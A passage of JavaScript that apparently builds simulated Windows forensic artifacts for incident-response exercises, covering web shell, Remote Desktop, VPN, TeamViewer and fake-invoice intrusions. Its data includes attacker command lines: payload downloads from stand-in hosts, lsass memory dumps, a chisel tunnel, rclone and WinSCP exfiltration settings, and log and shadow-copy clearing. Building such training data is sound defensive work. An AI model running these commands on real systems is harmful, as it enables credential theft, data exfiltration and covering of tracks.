        ["Mon 9 Mar, 00:40", "7-Zip packs 1.4 GB into Windows\\Temp, and the archive is copied into the uploads folder and fetched through the web site: one line of that night's web log, 1.4 GB. Customer files are opened in the same hours."],
        ["02:10", "Both archives are deleted. Their records are still in the file index."],
      ],
      tell() {
        server({ end: 10, web: [9, { 7: 31e6, 9: 94e6 }] });
        add(PORTAL + "\\Uploads", "photo_0412.aspx", 1900, d(7, "03:12:31"));
        compiled(d(7, "03:12:40"));
        ran("cmd.exe", "2023-01-01 10:02:00", d(9, "02:10:40")); ran("powershell.exe", "2023-01-01 10:00:00", d(8, "01:21:10"));
        look(7, "03:14");
        ran("certutil.exe", d(7, "03:16:02"));
        add(WTEMP, "sp.exe", 28e4, d(7, "03:16:20")); ran("sp.exe", d(7, "03:16:44"));
        add("inetpub\\wwwroot\\aspnet_client\\system_web\\4_0_30319", "error.aspx", 2400, d(7, "03:20:11"));
        compiled(d(7, "03:20:30"));
        add(WTEMP, "procdump64.exe", 4e5, d(7, "03:31:02")); ran("procdump64.exe", d(7, "03:31:20"));
        add(WTEMP, "lsass.dmp", 58e6, d(7, "03:31:31"));
        add(PD, "chisel.exe", 87e5, d(8, "01:05:10")); ran("chisel.exe", d(8, "01:06:00"), d(9, "02:05:00"));
        add(TASKS, "IIS Log Rotate", 3400, d(8, "01:20:19"));
        ran("7z.exe", d(9, "00:40:01"), d(9, "00:58:30"));
        add(WTEMP, "portal_db.7z", 14e8, d(9, "00:41:10"), d(9, "00:58:00"), "", "gone", d(9, "02:10:05"));
        add(PORTAL + "\\Uploads", "site-backup.zip", 14e8, d(9, "01:02:00"), d(9, "01:02:00"), "", "gone", d(9, "02:10:20"));
      },
      left(x) {
        // Nobody signs in here: the commands belong to the web site's own account and to SYSTEM.
        const web = "C:\\Windows\\System32\\inetsrv\\w3wp.exe", temp = "C:\\Windows\\Temp\\", tunnel = "C:\\ProgramData\\chisel.exe";
        x.actor = "SYSTEM";
        looked(x, "portal", 7, "03:14", web);
        x.process(at(7, "03:16:02"), "portal", "C:\\Windows\\System32\\certutil.exe", `certutil -urlcache -f https://files.example.net/sp.exe ${temp}sp.exe`, CMD);
        x.process(at(7, "03:16:44"), "portal", temp + "sp.exe", "sp.exe whoami", CMD);
        x.process(at(7, "03:31:20"), "SYSTEM", temp + "procdump64.exe", `procdump64.exe -ma 716 ${temp}lsass.dmp`, CMD);
        x.shell(at(8, "01:04:50"), "SYSTEM", `Invoke-WebRequest https://files.example.net/chisel.exe -OutFile ${tunnel}`);
        x.process(at(8, "01:06:00"), "SYSTEM", tunnel, "chisel.exe client tunnel.example.net:443", CMD);
        x.task("IIS Log Rotate", { who: "SYSTEM", command: tunnel, args: "client tunnel.example.net:443", trigger: "startup" });
        x.shell(at(8, "01:21:10"), "SYSTEM", "Get-ScheduledTask -TaskName 'IIS Log Rotate'");
        x.process(at(9, "00:40:01"), "SYSTEM", "C:\\Program Files\\7-Zip\\7z.exe", `7z.exe a ${temp}portal_db.7z "C:\\Example Ltd\\Customers"`, CMD);
        x.sent(tunnel, "SYSTEM", at(8, "01:06:00"), at(9, "02:05:00"), 64e6, 48e6);
        // The web site's own log has the way in: the upload, the first visit to the page and every order given through it.
        const from = "203.0.113.66", tool = "python-requests/2.31.0", page = "/Portal/Uploads/photo_0412.aspx", second = "/aspnet_client/system_web/4_0_30319/error.aspx", quick = { ip: from, ua: tool };
        x.served(6, [], 3000);
        x.served(7, [...["/Portal/admin/", "/Portal/backup/", "/Portal/web.config", "/Portal/.git/HEAD", "/Portal/old/", "/Portal/test.aspx", "/Portal/phpinfo.php", "/Portal/console/"].map((p, i) => ({ ...quick, t: `03:0${2 + (i >> 2)}:${10 + i * 5}`, page: p, status: 404, times: 6, every: 1 })),
          { t: "03:10:40", ip: from, page: "/Portal/Upload.aspx" }, { t: "03:12:31", ip: from, method: "POST", page: "/Portal/Upload.aspx", referer: "https://portal.example.com/Portal/Upload.aspx" },
          { ...quick, t: "03:12:40", page }, { ...quick, t: "03:14:02", method: "POST", page, times: 22, every: 24 }, { ...quick, t: "03:20:30", page: second }, { ...quick, t: "03:21:05", method: "POST", page: second, times: 30, every: 27 }], 4000);
        x.served(8, [{ ...quick, t: "01:03:40", method: "POST", page: second, times: 41, every: 26 }], 3000);
        x.served(9, [{ ...quick, t: "00:38:50", method: "POST", page: second, times: 60, every: 21 }, { ...quick, t: "01:58:04", page: "/Portal/Uploads/site-backup.zip", sent: 14e8, took: 33e5 }, { ...quick, t: "02:09:10", method: "POST", page: second, times: 5, every: 20 }], 4000);
        // What a web site sends goes out through Windows itself, so SRUM has it under System.
        x.sent("System", "SYSTEM", at(9, "01:03:00"), at(9, "01:58:00"), 14.1e8, 2e7);
      },
    },
    {
      id: "rdp", title: "Remote Desktop open to the internet", days: "15 March", tag: "Remote Desktop",
      line: "An old account with a weak password is guessed. One night, start to finish, ending with the logs cleared.",
      took: [15, 4, /\\(HR|Payroll|Finance\\Bank)\\/],
      steps: [
        ["Sun 15 Mar, 02:47", "After weeks of guesses from the internet, the account named support signs in by Remote Desktop for the first time. Windows makes its profile at that moment."],
        ["02:50", "Looking around, then two network scanners are dropped in the account's Music folder."],
        ["03:10", "mimikatz runs and a copy of the sign-in process's memory is written beside it."],
        ["03:40", "Remote Desktop is started from here to reach other machines, and PsExec follows."],
        ["04:30", "MEGAsync is installed inside the profile and runs until 06:50. HR, payroll and bank files are opened in the same hours."],
        ["06:55", "wevtutil clears the event logs and vssadmin removes the shadow copies. The backup agent had put a copy of two of the logs aside at 06:00, so the weeks of guesses can still be read."],
      ],
      tell() {
        const MUSIC = home(X) + "\\Music";
        server({ end: 16, cleared: d(15, "06:55:10"), saved: d(15, "06:00:00") });
        profile(X, d(15, "02:47:31"), d(15, "06:58:00"));
        look(15, "02:50");
        add(MUSIC, "netscan.exe", 12e6, d(15, "02:55:00")); ran("netscan.exe", d(15, "02:55:40"));
        add(MUSIC, "Advanced_IP_Scanner.exe", 2e7, d(15, "02:57:00")); ran("advanced_ip_scanner.exe", d(15, "02:57:30"));
        add(MUSIC + "\\x64", "mimikatz.exe", 13e5, d(15, "03:10:10")); ran("mimikatz.exe", d(15, "03:11:00"));
        add(MUSIC + "\\x64", "lsass.dmp", 61e6, d(15, "03:12:41"));
        ran("mstsc.exe", d(15, "03:40:00"), d(15, "04:20:00"));
        add(local(X) + "\\Microsoft\\Terminal Server Client\\Cache", "Cache0000.bin", 9e6, d(15, "03:41:00"), d(15, "04:22:00"));
        add(MUSIC, "PsExec64.exe", 8e5, d(15, "04:05:00")); add(W, "PSEXESVC.exe", 38e4, d(15, "04:05:43")); ran("psexesvc.exe", d(15, "04:05:53"));
        add(local(X) + "\\MEGAsync", "MEGAsync.exe", 5e7, d(15, "04:30:00")); add(local(X) + "\\Mega Limited\\MEGAsync", "MEGAsync.cfg", 4e3, d(15, "04:31:00"), d(15, "06:50:00"));
        ran("megasync.exe", d(15, "04:31:10"), d(15, "06:50:00"));
        recent(X, 15, 4, ["HR", "Payroll", "Finance", "Bank", "Customers"]); papers(X, this, 5);
        ran("cmd.exe", "2023-01-01 10:02:00", d(15, "06:54:50")); ran("wevtutil.exe", d(15, "06:55:02")); ran("vssadmin.exe", d(15, "06:56:10"));
      },
      left(x) {
        const GUESSER = "203.0.113.50", music = `C:\\${home(X)}\\Music\\`, mega = `C:\\${local(X)}\\MEGAsync\\MEGAsync.exe`;
        x.actor = X;
        // Three weeks of guesses, at first at names every machine has, until one of them is right.
        const from = seconds("2026-02-22 01:10:00"), until = at(15, "02:46:40");
        for (let i = 0; i < 300; i++) x.failed(from + Math.floor((until - from) * i / 299) - (i < 299 ? between(0, 900) : 0), i > 250 ? X : pick(["administrator", "admin", "user", "test", "backup", X]), GUESSER);
        // The guesses were made at the file sharing port, so the one that worked is counted by User Access Logging too.
        x.reached(X, GUESSER, at(15, "02:46:52"), 3);
        x.signIn(at(15, "02:47:29"), X, 10, GUESSER); x.session(X, at(15, "02:47:31"), at(15, "06:58:00"), GUESSER);
        x.account(X, { made: "2021-11-03 10:15:00", set: "2021-11-03 10:15:00", last: d(15, "02:47:29"), failed: d(15, "02:46:40"), times: 1 });
        // The IT team uses Remote Desktop too, from inside.
        x.signIn(at(11, "10:05:12"), A, 10, "10.0.0.15"); x.session(A, at(11, "10:05:14"), at(11, "10:31:00"), "10.0.0.15");
        x.user(X).hand.push("netscan.exe", "advanced_ip_scanner.exe", "mimikatz.exe", "mstsc.exe", "megasync.exe", "cmd.exe");
        looked(x, X, 15, "02:50");
        x.process(at(15, "02:55:40"), X, music + "netscan.exe", `"${music}netscan.exe"`, DESKTOP);
        x.process(at(15, "02:57:30"), X, music + "Advanced_IP_Scanner.exe", `"${music}Advanced_IP_Scanner.exe"`, DESKTOP);
        x.process(at(15, "03:11:00"), X, music + "x64\\mimikatz.exe", `"${music}x64\\mimikatz.exe"`, DESKTOP);
        x.process(at(15, "04:05:40"), X, music + "PsExec64.exe", "PsExec64.exe \\\\WS01 cmd", CMD);
        x.wentTo(X, "WS01", at(15, "03:40:00"), "WS01\\svc_backup"); x.wentTo(X, "10.0.0.31", at(15, "04:20:00"), "");
        x.shared(X, "\\\\WS01\\ADMIN$", at(15, "04:06:10"));
        x.service("PSEXESVC", "%SystemRoot%\\PSEXESVC.exe", at(15, "04:05:43"), X, 3);
        x.installed("MEGAsync", "5.2", "Mega Limited", at(15, "04:30:20"), `C:\\${local(X)}\\MEGAsync\\`, X);
        x.starts(X, "MEGAsync", `"${mega}"`, at(15, "04:31:10"));
        x.typedPaths(X, ["C:\\Example Ltd\\Finance\\Bank", "\\\\WS01\\C$", "C:\\Example Ltd"], at(15, "04:40:00"));
        x.sent(mega, X, at(15, "04:31:10"), at(15, "06:50:00"), 31e8, 44e6);
        x.cleared(X, at(15, "06:55:10"));
      },
    },
    {
      id: "vpn", title: "A stolen VPN password (FortiGate)", days: "10 to 12 March", tag: "Stolen password",
      line: "Someone signs in to the firewall's VPN as a member of staff. The firewall keeps its own logs, so this drive only shows what came next.",
      took: [11, 22, /\\(HR|Payroll|Finance)\\/],
      steps: [
        ["Tue 10 Mar, 01:14", "m.madeup, who has never used this server, signs in at it for the first time, in the middle of the night. Nothing of the VPN itself is on this drive."],
        ["01:20", "Looking around, then AdFind and SharpHound map the domain's accounts and computers."],
        ["Wed 11 Mar, 00:30", "A copy of the Active Directory database, ntds.dit, is written to Windows\\Temp: every account's password hash."],
        ["00:50", "PsExec is used to reach other servers, and an SSH server is set up here as a second way in."],
        ["23:10", "7-Zip packs the finance and HR shares into PerfLogs. Those files are opened in the same hour."],
        ["23:40", "rclone is put in Users\\Public under the name svchost.exe, with its settings file. A renamed tool is not found by its name, but a Windows program outside the Windows folder is."],
        ["Thu 12 Mar, 03:20", "A scheduled task is added and the archives are deleted."],
      ],
      tell() {
        server({ end: 13 });
        profile(M, d(10, "01:14:22"), d(12, "03:35:00"));
        look(10, "01:20", ["dsquery.exe"]);
        add(home(M) + "\\Downloads", "AdFind.exe", 17e5, d(10, "01:31:00")); ran("adfind.exe", d(10, "01:31:40"));
        add(PUB, "SharpHound.exe", 12e5, d(10, "01:45:00")); ran("sharphound.exe", d(10, "01:46:10"));
        add(PUB, "20260310014812_BloodHound.zip", 2e5, d(10, "01:48:12"));
        add(WTEMP + "\\dump\\Active Directory", "ntds.dit", 48e6, d(11, "00:30:00"));
        add(PUB, "PsExec64.exe", 8e5, d(11, "00:50:00")); add(W, "PSEXESVC.exe", 38e4, d(11, "00:50:43")); ran("psexesvc.exe", d(11, "00:50:53"));
        add(PD + "\\ssh", "sshd_config", 2300, d(11, "01:10:00")); add(PD + "\\ssh", "administrators_authorized_keys", 600, d(11, "01:11:00"));
        ran("7z.exe", d(11, "23:10:01"), d(11, "23:36:30"));
        add("PerfLogs", "fin.7z", 19e8, d(11, "23:11:40"), d(11, "23:24:00"), "", "gone", d(12, "03:21:10"));
        add("PerfLogs", "hr.7z", 22e8, d(11, "23:25:00"), d(11, "23:36:00"), "", "gone", d(12, "03:21:10"));
        add(PUB, "svchost.exe", 58e6, d(11, "23:40:10"));
        add(home(M) + "\\.config\\rclone", "rclone.conf", 620, d(11, "23:41:02"), d(11, "23:41:50"));
        recent(M, 11, 22, ["Finance", "Bank", "HR", "Payroll", "Legal"]); papers(M, this, 4);
        add(roam(M) + "\\Microsoft\\Windows\\PowerShell\\PSReadLine", "ConsoleHost_history.txt", 900, d(10, "01:22:00"), d(12, "03:19:20"));
        add(TASKS, "UpdateCheckSvc", 3400, d(12, "03:20:00"));
      },
      left(x) {
        // The firewall gives a VPN user an address of its own, so the sign-in looks like one from inside.
        const POOL = "10.212.134.200", down = `C:\\${home(M)}\\Downloads\\`, conf = `C:\\${home(M)}\\.config\\rclone\\rclone.conf`, tool = "C:\\Users\\Public\\svchost.exe";
        x.actor = M; x.shares = true;
        for (const [day, on, off] of [[10, "01:14:22", "02:20:00"], [11, "00:21:00", "01:40:00"], [11, "22:05:10", "23:59:00"], [12, "00:00:30", "03:35:00"]]) { x.signIn(at(day, on) - 2, M, 10, POOL); x.session(M, at(day, on), at(day, off), POOL); x.reached(M, POOL, at(day, on) + 240, 46); }
        x.user(M).hand.push("adfind.exe", "sharphound.exe", "7z.exe");
        looked(x, M, 10, "01:20");
        x.history(M, ["whoami", "nltest /dclist:example", "dsquery server", `cd ${down.slice(0, -1)}`, ".\\AdFind.exe -h", "cd C:\\Users\\Public", ".\\SharpHound.exe --help", ".\\PsExec64.exe \\\\WS01 cmd", ".\\svchost.exe config",
          `.\\svchost.exe copy C:\\PerfLogs offsite:archive --config ${conf}`, "Get-ScheduledTask -TaskName UpdateCheckSvc"]);
        x.shell(at(10, "01:30:20"), M, `Invoke-WebRequest https://files.example.net/AdFind.zip -OutFile ${down}AdFind.zip`);
        x.process(at(10, "01:31:40"), M, down + "AdFind.exe", "AdFind.exe -h", CMD);
        x.process(at(10, "01:46:10"), M, "C:\\Users\\Public\\SharpHound.exe", "SharpHound.exe --help", CMD);
        x.process(at(11, "00:29:10"), M, "C:\\Windows\\System32\\ntdsutil.exe", "ntdsutil", CMD);
        x.process(at(11, "00:50:41"), M, "C:\\Users\\Public\\PsExec64.exe", "PsExec64.exe \\\\WS01 cmd", CMD);
        x.shared(M, "\\\\WS01\\ADMIN$", at(11, "00:51:30")); x.shared(M, "\\\\FS01\\Finance", at(11, "22:07:00")); x.shared(M, "\\\\FS01\\HR", at(11, "22:08:00"));
        x.service("PSEXESVC", "%SystemRoot%\\PSEXESVC.exe", at(11, "00:50:43"), M, 3);
        x.service("sshd", "%SystemRoot%\\System32\\OpenSSH\\sshd.exe", at(11, "01:10:20"), M, 2, "OpenSSH SSH Server");
        x.process(at(11, "23:10:01"), M, "C:\\Program Files\\7-Zip\\7z.exe", "7z.exe a C:\\PerfLogs\\fin.7z \\\\FS01\\Finance", CMD);
        x.process(at(11, "23:25:00"), M, "C:\\Program Files\\7-Zip\\7z.exe", "7z.exe a C:\\PerfLogs\\hr.7z \\\\FS01\\HR", CMD);
        x.process(at(11, "23:42:10"), M, tool, `svchost.exe copy C:\\PerfLogs offsite:archive --config ${conf}`, CMD);
        x.typedPaths(M, ["C:\\PerfLogs", "\\\\FS01\\HR", "\\\\FS01\\Finance"], at(11, "23:09:20"));
        x.packed(M, ["C:\\PerfLogs\\hr.7z", "C:\\PerfLogs\\fin.7z"], at(11, "23:25:00"));
        x.rclone(M, { offsite: { type: "sftp", host: "files.example.net", user: "archive", pass: "made-up" } });
        x.sent(tool, M, at(11, "23:42:10"), at(12, "03:12:00"), 41.6e8, 38e6);
        x.task("UpdateCheckSvc", { who: M, command: tool, args: `sync \\\\FS01\\Finance offsite:finance --config ${conf}`, trigger: "daily" });
      },
    },
    {
      id: "teamviewer", title: "TeamViewer left with a weak password", days: "20 to 21 March", tag: "Remote support tool",
      line: "The IT supplier's TeamViewer has been here since 2024. One Friday night someone else uses it.",
      took: [21, 0, /\\(HR|Payroll|Finance\\Bank)\\/],
      steps: [
        ["Fri 20 Mar, 23:41", "A TeamViewer session comes in. Nothing new is installed, so the only signs are TeamViewer's own log and its list of sessions changing at night."],
        ["23:44", "The saved passwords of every browser profile are opened, then the password manager's database."],
        ["23:52", "LaZagne, a password collector, is downloaded and run, then deleted."],
        ["Sat 21 Mar, 00:10", "HR, payroll and bank folders are opened by hand. Files sent with TeamViewer's own file transfer leave no tool to find: only its log, which is ten times its usual size."],
        ["00:40", "7-Zip packs 1.2 GB into Users\\Public\\Documents."],
        ["01:30", "AnyDesk is installed with a start-up shortcut, as a second way in."],
        ["02:10", "The session ends."],
      ],
      tell() {
        server({ end: 21, stolen: [20, 23], support: [d(21, "02:10:09"), d(21, "02:10:04"), d(20, "23:41:02")] });
        add(home(J) + "\\Documents", "Passwords.kdbx", 48e3, "2023-03-03 10:00:00", d(1, "09:00:00"), d(20, "23:47:30"));
        add(home(J) + "\\Downloads", "lazagne.exe", 9e6, d(20, "23:52:00"), d(20, "23:52:00"), "", "gone"); ran("lazagne.exe", d(20, "23:52:30"));
        recent(J, 21, 0, ["HR", "Staff files", "Payroll", "Finance", "Bank"]); papers(J, this, 5);
        ran("7z.exe", d(21, "00:40:01"), d(21, "00:55:30"));
        add(PUB + "\\Documents", "scan.7z", 12e8, d(21, "00:41:00"), d(21, "00:55:00"));
        add(home(J) + "\\Downloads", "AnyDesk.exe", 53e5, d(21, "01:30:40"));
        add("Program Files (x86)\\AnyDesk", "AnyDesk.exe", 53e5, d(21, "01:31:10"));
        add(PD + "\\AnyDesk", "ad_svc.trace", 48e3, d(21, "01:32:01"), d(21, "02:09:00"));
        add(PD + "\\AnyDesk", "connection_trace.txt", 400, d(21, "01:35:12"));
        ran("anydesk.exe", d(21, "01:31:20"), d(21, "01:35:00"));
        add(PD + STARTUP, "AnyDesk.lnk", 1200, d(21, "01:31:15"));
      },
      left(x) {
        const any = "C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe";
        x.viewer.push({ id: "1407700912", name: "DESKTOP-SAMPLE", t: at(20, "23:41:02"), end: at(21, "02:10:04"), account: J, sort: "RemoteControl" });
        x.user(J).hand.push("lazagne.exe", "7z.exe", "anydesk.exe");
        x.visit(J, at(20, "23:50:40"), "https://files.example.net/tools", "Index of /tools");
        x.got(J, at(20, "23:51:50"), "https://files.example.net/tools/lazagne.exe", 9e6, 6);
        x.process(at(20, "23:52:30"), J, `C:\\${home(J)}\\Downloads\\lazagne.exe`, "lazagne.exe --help", CMD);
        x.typedPaths(J, ["C:\\Users\\Public\\Documents", "C:\\Example Ltd\\HR"], at(21, "00:39:20"));
        x.process(at(21, "00:40:01"), J, "C:\\Program Files\\7-Zip\\7z.exe", "7z.exe a C:\\Users\\Public\\Documents\\scan.7z \"C:\\Example Ltd\\HR\"", DESKTOP);
        x.packed(J, ["C:\\Users\\Public\\Documents\\scan.7z"], at(21, "00:41:00"));
        x.sent("C:\\Program Files\\TeamViewer\\TeamViewer.exe", J, at(20, "23:41:02"), at(21, "02:10:04"), 27e8, 9e7);
        x.visit(J, at(21, "01:29:50"), "https://anydesk.com/en/downloads/windows", "AnyDesk for Windows");
        x.got(J, at(21, "01:30:34"), "https://download.anydesk.com/AnyDesk.exe", 53e5);
        x.installed("AnyDesk", "ad 9.0", "AnyDesk Software GmbH", at(21, "01:31:12"), "C:\\Program Files (x86)\\AnyDesk\\");
        x.service("AnyDesk", `"${any}" --service`, at(21, "01:31:14"), J, 2, "AnyDesk Service");
        x.link("AnyDesk.lnk", { target: any, args: "--control" });
        x.traces("ad_svc.trace", [{ t: at(21, "01:32:01"), says: "main - Service started" }, { t: at(21, "01:34:52"), from: "198.51.100.77:51820" }, { t: at(21, "01:34:58"), accepted: true }, { t: at(21, "02:09:00"), says: "main - Session closed" }]);
        x.sessions([{ t: at(21, "01:35:00"), how: "User", id: "731900245" }]);
        x.sent(any, J, at(21, "01:32:01"), at(21, "02:09:00"), 21e6, 6e6);
      },
    },
    {
      id: "screenconnect", title: "A fake invoice that installs ScreenConnect", days: "16 to 18 March", tag: "Fake invoice",
      line: "An email attachment is a remote support tool pointed at someone else's server. Everything after is done through it.",
      took: [18, 22, /\\(Customers|Finance\\Bank)\\/],
      steps: [
        ["Mon 16 Mar, 10:22", "s.sample opens an invoice from an email. It is a ScreenConnect installer, and the ScreenConnect service is running a minute later."],
        ["10:31", "Commands are run through it. ScreenConnect writes each one to a small script file before running it."],
        ["10:40", "Looking around, then a network scanner is sent over."],
        ["Tue 17 Mar, 20:15", "procdump64 copies the sign-in process's memory into ProgramData, and the browsers' saved passwords are opened."],
        ["20:40", "A second remote tool, the Atera agent, is installed in case the first is found."],
        ["Wed 18 Mar, 22:05", "WinSCP is put in Users\\Public and runs until 23:30. Customer and bank files are opened in the same hours."],
        ["23:49", "A clean-up script runs and is deleted."],
      ],
      tell() {
        const SC = "Program Files (x86)\\ScreenConnect Client (a1b2c3d4e5f6a7b8)", RUN = W + "\\SystemTemp\\ScreenConnect\\25.2.4.9229";
        server({ end: 19, stolen: [17, 20] });
        add(home(S) + "\\Downloads", "Invoice INV-20418.exe", 54e5, d(16, "10:22:05"));
        add(SC, "ScreenConnect.ClientService.exe", 95e3, d(16, "10:23:10")); add(SC, "ScreenConnect.WindowsClient.exe", 6e5, d(16, "10:23:10"));
        ran("screenconnect.clientservice.exe", d(16, "10:23:30"), d(18, "23:50:00")); ran("screenconnect.windowsclient.exe", d(16, "10:23:41"), d(18, "22:01:00"));
        add(RUN, hex().toLowerCase() + "run.ps1", 300, d(16, "10:31:12")); add(RUN, hex().toLowerCase() + "run.cmd", 120, d(16, "10:40:02")); add(RUN, hex().toLowerCase() + "run.ps1", 410, d(17, "20:14:40"));
        ran("powershell.exe", "2023-01-01 10:00:00", d(17, "20:14:44")); ran("cmd.exe", "2023-01-01 10:02:00", d(18, "23:49:40"));
        look(16, "10:40");
        add(home(S) + "\\Documents\\ConnectWiseControl\\Files", "netscan.exe", 12e6, d(16, "10:52:00")); ran("netscan.exe", d(16, "10:53:10"));
        add(PD, "procdump64.exe", 4e5, d(17, "20:15:02")); ran("procdump64.exe", d(17, "20:15:30")); add(PD, "lsass.dmp", 6e7, d(17, "20:15:41"));
        add("Program Files\\ATERA Networks\\AteraAgent", "AteraAgent.exe", 2e5, d(17, "20:40:00")); ran("ateraagent.exe", d(17, "20:40:30"), d(19, "01:00:00"));
        add(PUB, "WinSCP.exe", 26e6, d(18, "22:05:00")); add(roam(S), "WinSCP.ini", 8e3, d(18, "22:06:00"), d(18, "23:31:00")); ran("winscp.exe", d(18, "22:06:30"), d(18, "23:30:00"));
        recent(S, 18, 22, ["Customers", "Accounts", "Finance", "Bank"]); papers(S, this, 5);
        add(PUB, "clean.bat", 300, d(18, "23:49:30"), d(18, "23:49:30"), "", "gone", d(18, "23:49:52"));
      },
      left(x) {
        const SC = "C:\\Program Files (x86)\\ScreenConnect Client (a1b2c3d4e5f6a7b8)\\", files = `C:\\${home(S)}\\Documents\\ConnectWiseControl\\Files\\`, invoice = `C:\\${home(S)}\\Downloads\\Invoice INV-20418.exe`;
        const atera = "C:\\Program Files\\ATERA Networks\\AteraAgent\\", dump = "C:\\ProgramData\\procdump64.exe", copier = "C:\\Users\\Public\\WinSCP.exe";
        x.actor = S;
        x.visit(S, at(16, "10:20:50"), "https://mail.example.com/inbox", "Inbox");
        x.visit(S, at(16, "10:21:30"), "https://billing.example.net/invoice/20418", "Your invoice is ready");
        x.got(S, at(16, "10:21:59"), "https://billing.example.net/invoice/20418/download", 54e5, 5, "Invoice INV-20418.exe");
        x.user(S).hand.push("invoice inv-20418.exe", "netscan.exe", "winscp.exe");
        x.process(at(16, "10:22:35"), S, invoice, `"${invoice}"`, DESKTOP);
        x.service("ScreenConnect Client (a1b2c3d4e5f6a7b8)", `"${SC}ScreenConnect.ClientService.exe" "?e=Access&y=Guest&h=relay.example.net&p=8041"`, at(16, "10:23:12"), S, 2);
        x.installed("ScreenConnect Client (a1b2c3d4e5f6a7b8)", "25.2.4.9229", "ScreenConnect Software", at(16, "10:23:14"), SC);
        x.shell(at(16, "10:31:14"), "SYSTEM", "Get-ComputerInfo | Select-Object CsName, OsName");
        looked(x, "SYSTEM", 16, "10:40", SC + "ScreenConnect.ClientService.exe");
        x.process(at(16, "10:53:10"), S, files + "netscan.exe", `"${files}netscan.exe"`, DESKTOP);
        x.shell(at(17, "20:14:44"), "SYSTEM", `Invoke-WebRequest https://files.example.net/procdump64.exe -OutFile ${dump}`);
        x.process(at(17, "20:15:30"), "SYSTEM", dump, "procdump64.exe -ma 716 C:\\ProgramData\\lsass.dmp", CMD);
        x.service("AteraAgent", `"${atera}AteraAgent.exe"`, at(17, "20:40:10"), "SYSTEM", 2);
        x.installed("AteraAgent", "1.8.7", "Atera networks", at(17, "20:40:12"), atera);
        x.process(at(18, "22:06:30"), S, copier, `"${copier}"`, DESKTOP);
        x.winscp(S, [{ name: "drop", host: "files.example.net", port: 22, user: "drop" }]);
        x.typedPaths(S, ["C:\\Users\\Public", "C:\\Example Ltd\\Customers"], at(18, "22:07:20"));
        x.process(at(18, "23:49:40"), "SYSTEM", CMD, "cmd.exe /c C:\\Users\\Public\\clean.bat", SC + "ScreenConnect.ClientService.exe");
        x.sent(SC + "ScreenConnect.ClientService.exe", "SYSTEM", at(16, "10:23:30"), at(18, "23:50:00"), 21e7, 5e7);
        x.sent(copier, S, at(18, "22:06:30"), at(18, "23:30:00"), 18.4e8, 21e6);
      },
    },
    {
      id: "full", title: "The long one: two weeks, everything at once", days: "2 to 20 March", tag: "Everything at once",
      line: "A pasted command, a remote control tool, passwords, other servers, ways back in, packing, sending and clearing up. Nearly every kind of finding is in it.",
      took: [12, 22, /\\(HR|Payroll|Finance\\Bank)\\/],
      steps: [
        ["Mon 2 Mar", "A pasted command lets someone in, and a task and a browser extension keep them in."],
        ["Wed 4 Mar", "AnyDesk, a remote control tool, is installed."],
        ["Thu 5 and Fri 6 Mar", "Looking around: network scanners, AdFind and SharpHound."],
        ["Mon 9 Mar", "Passwords: mimikatz, a memory dump, copies of the password registry files, and every saved password, key and vault opened."],
        ["Tue 10 Mar", "Moving to other machines with PsExec and Remote Desktop, tunnels out, a port passed on to another machine, and a copy of the Active Directory database."],
        ["Wed 11 Mar", "Ways back in: a new account named support, scheduled tasks, start-up items, a sign-in script, and two programs with their created times set back."],
        ["Thu 12 Mar", "The shares are read, a USB drive is looked through, and archives are packed."],
        ["Fri 13 Mar", "Sending it out with MEGAsync, rclone and WinSCP."],
        ["Sat 14 Mar", "A driver with a known weakness is brought in under another name. Sign-ins no longer recorded, logs cleared, shadow copies removed, tools deleted. The backup agent's copy of two of the logs, from 02:00, was missed."],
        ["Fri 20 Mar", "Back again through AnyDesk."],
      ],
      tell() {
        server({ end: 14, stolen: [9, 22], cleared: d(14, "02:02:09"), saved: d(14, "02:00:00"), typed: d(10, "23:35:00") });
      // Monday 2 March: a pasted command lets someone in.
      ran("mshta.exe", d(2, "14:02:11")); ran("finger.exe", d(2, "14:02:19")); ran("ct.exe", d(2, "14:02:24")); ran("wscript.exe", d(2, "14:03:20"));
      add(local(J) + "\\Temp", "ct.exe", 16e3, d(2, "14:02:17"));
      add(local(J) + "\\Temp", "a1.ps1", 3100, d(2, "14:02:40"));
      add(local(J) + "\\Temp", "stage.vbs", 900, d(2, "14:03:15"));
      add(roam(J), "script.ps1", 2200, d(2, "14:03:05"));
      add(local(J) + "\\WPy64-31180\\python", "pythonw.exe", 1e5, d(2, "14:05:40"));
      ran("pythonw.exe", d(2, "14:06:02"), d(20, "09:14:00"));
      add(TASKS, "SoftwareProtection", 3300, d(2, "14:07:30"));
      add(`${local(J)}\\Google\\Chrome\\User Data\\Default\\Extensions\\abcdefghijklmnopabcdefghijklmnop\\1.2_0`, "manifest.json", 1400, d(2, "14:01:20"));
      ran("powershell.exe", "2023-01-01 10:00:00", d(13, "22:05:50")); ran("cmd.exe", "2023-01-01 10:02:00", d(14, "02:01:00"));
      ran("certutil.exe", d(3, "09:40:12")); ran("bitsadmin.exe", d(3, "09:41:02"));
      add(local(J) + "\\Temp", "upd.bat", 400, d(3, "09:42:00"));
      add(roam(J) + "\\Microsoft\\Windows\\PowerShell\\PSReadLine", "ConsoleHost_history.txt", 4e3, "2022-04-04 12:00:00", d(13, "22:20:00"));
      // Wednesday 4 March: a remote control tool goes on.
      add(home(J) + "\\Downloads", "AnyDesk.exe", 53e5, d(4, "19:01:40"));
      add("Program Files (x86)\\AnyDesk", "AnyDesk.exe", 53e5, d(4, "19:02:10"));
      add(PD + "\\AnyDesk", "ad_svc.trace", 48e3, d(4, "19:03:01"), d(20, "09:31:00"));
      add(PD + "\\AnyDesk", "connection_trace.txt", 400, d(4, "19:05:12"), d(20, "09:12:02"));
      add(roam(J) + "\\AnyDesk", "ad.trace", 9e4, d(4, "19:02:30"), d(13, "21:40:00"));
      ran("anydesk.exe", d(4, "19:02:20"), d(20, "09:11:40"));
      add(PD + STARTUP, "AnyDesk.lnk", 1200, d(4, "19:02:15"));
      // Thursday 5 and Friday 6 March: looking around.
      ran("whoami.exe", d(5, "20:10:02"), d(10, "21:31:00")); ran("nltest.exe", d(5, "20:10:40")); ran("systeminfo.exe", d(5, "20:11:15")); ran("quser.exe", d(5, "20:12:00"));
      ran("dsquery.exe", d(5, "20:20:00")); ran("adfind.exe", d(5, "20:31:10"));
      add(PUB, "netscan.exe", 12e6, d(5, "20:40:00"));
      add(PUB + "\\Tools", "Advanced_IP_Scanner.exe", 2e7, d(5, "20:44:00"));
      add(PUB, "SharpHound.exe", 12e5, d(6, "21:02:00")); ran("sharphound.exe", d(6, "21:03:10"));
      add(PUB, "20260306210512_BloodHound.zip", 2e5, d(6, "21:05:12"));
